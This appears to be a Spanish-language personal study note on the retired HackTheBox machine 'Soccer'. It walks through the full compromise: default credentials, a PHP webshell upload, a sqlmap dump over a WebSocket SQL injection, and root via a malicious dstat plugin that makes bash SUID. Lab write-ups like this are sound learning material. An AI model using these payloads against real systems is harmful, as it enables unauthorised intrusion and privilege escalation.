---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Soccer"
formato: máquina
leido: 
aliases:
  - HTB Soccer
  - Soccer
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-soccer

## De qué va

Máquina **Soccer** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root**: credenciales por defecto dan upload, un vhost oculto tiene **SQLi sobre WebSocket**, y el root es `doas` sobre **dstat** (carga de plugins).

## Cadena en una línea

`/tiny` = **Tiny File Manager** con `admin:admin@123` (default) → subo webshell → `www-data` → config de nginx revela `soc-player.soccer.htb` → login sobre **WebSocket** (9091) con **SQLi boolean-based** en `id` → `sqlmap` sobre `ws://` dumpea `player:PlayerOftheMatch2022` → SSH → `doas` permite `dstat` como root → **plugin malicioso** en `/usr/local/share/dstat/` → SUID bash → `root`.

## Foothold — default creds → webshell

> **Técnica:** [[MOC - File upload]] · [[Credenciales por defecto - matriz de referencia]]
>
> 1. `wfuzz` → `/tiny` = Tiny File Manager. Creds por defecto `admin:admin@123`.
> 2. Subo `<?php system($_REQUEST['cmd']); ?>` a `/tiny/uploads/` → RCE → reverse shell.
> 3. **Confirma:** shell `www-data`.

^foothold

## Lateral — SQLi sobre WebSocket

> **Técnica:** [[MOC - SQL injection]] · [[WebSocket - confianza del canal]] · [[SQLi - canal booleano ciego]] · [[sqlmap]]
>
> 1. `/etc/nginx/sites-available/soc-player.htb` revela el vhost `soc-player.soccer.htb`. Su login usa **WebSocket** (9091); el campo `id` es **SQLi boolean-based**.
> 2. `sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id":"1"}' --technique B -D soccer_db -T accounts --dump` → `player:PlayerOftheMatch2022`.
> 3. **Confirma:** `ssh player@...`; `user.txt`.

^lateral

## Root — doas + dstat plugin

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (doas) · [[dstat - carga de plugin arbitrario]]
>
> 1. `find / -perm -4000` → `/usr/local/bin/doas`. `doas.conf`: `permit nopass player as root cmd /usr/bin/dstat`.
> 2. **dstat** carga plugins de `/usr/local/share/dstat/` (escribible por `player`). Creo `dstat_pwned.py`:
>    ```python
>    import os; os.system('chmod u+s /bin/bash')
>    ```
> 3. `doas /usr/bin/dstat --pwned` (como root) → SUID bash → `bash -p`.
> 4. **Confirma:** `whoami` → `root`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[WebSocket - confianza del canal]] · [[dstat - carga de plugin arbitrario]] · [[Credenciales por defecto - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-soccer`)
- [ ] Candidato a zettel: **SQLi sobre WebSocket** (sqlmap soporta `ws://`; el payload va en el JSON). Enlace naranja arriba.
- [ ] Candidato a fila de matriz: **`doas`/`sudo` sobre binario con carga de plugins** (dstat, igual que GTFOBins: Python path del plugin es escribible). Comparte familia con [[@htb-pandora]] (PATH hijack).

## Notas

Dos vectores menos comunes en un box fácil: la **SQLi viaja sobre WebSocket** (no es un parámetro HTTP clásico, pero sqlmap lo soporta con `ws://`), y el privesc es **dstat cargando un plugin** desde un directorio escribible — variante de "binario que ejecuta código que controlás". El resto es default creds + webshell.
